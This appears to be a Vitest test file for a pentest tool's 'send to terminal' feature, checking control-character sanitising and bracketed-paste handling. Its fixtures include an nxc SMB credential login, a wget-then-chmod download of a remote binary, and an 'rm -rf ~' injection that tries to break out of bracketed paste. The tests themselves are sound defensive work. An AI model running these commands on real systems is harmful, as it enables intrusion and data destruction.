import { describe, expect, it } from "vitest";
import { heldBackLines, sendableText } from "../../../engines/terminal/sendText";

describe("sendableText (Send to terminal, RAV-89)", () => {
  it("keeps a filled command as it is, quoting included", () => {
    expect(sendableText("nxc smb 198.51.100.22 -u 'zzuser' -p 'P@ss w0rd!'")).toBe("nxc smb 198.51.100.22 -u 'zzuser' -p 'P@ss w0rd!'");
  });

  it("drops trailing line breaks, so no Enter is typed", () => {
    expect(sendableText("whoami\n")).toBe("whoami");
    expect(sendableText("whoami\r\n\r\n")).toBe("whoami");
  });

  it("keeps the line breaks inside a multi-line command, as line feeds, and its tabs", () => {
    expect(sendableText("cd /tmp\r\nwget http://192.0.2.10/zz\n\tchmod +x zz")).toBe("cd /tmp\nwget http://192.0.2.10/zz\n\tchmod +x zz");
  });

  it("drops ESC and every other control character, so a value can't end the bracketed paste and type keys", () => {
    expect(sendableText("echo zz\u001b[201~\rrm -rf ~\u0003\u0007\u007f\u009b")).toBe("echo zz[201~\nrm -rf ~");
  });
});

describe("heldBackLines (Send to terminal, RAV-157)", () => {
  it("holds back a multi-line command for a shell with bracketed paste off, counting its lines", () => {
    expect(heldBackLines("cd /tmp\nwget http://192.0.2.10/zz\nchmod +x zz", false)).toBe(3);
  });

  it("sends a multi-line command at once with bracketed paste on", () => {
    expect(heldBackLines("cd /tmp\nid", true)).toBe(0);
  });

  it("holds back a multi-line command while no pane has read the mode, as if it were off", () => {
    expect(heldBackLines("cd /tmp\nid", null)).toBe(2);
  });

  it("sends one line at once, bracketed paste on or off", () => {
    expect(heldBackLines("whoami", false)).toBe(0);
    expect(heldBackLines(sendableText("whoami\n"), false)).toBe(0);
    expect(heldBackLines("whoami", null)).toBe(0);
  });
});
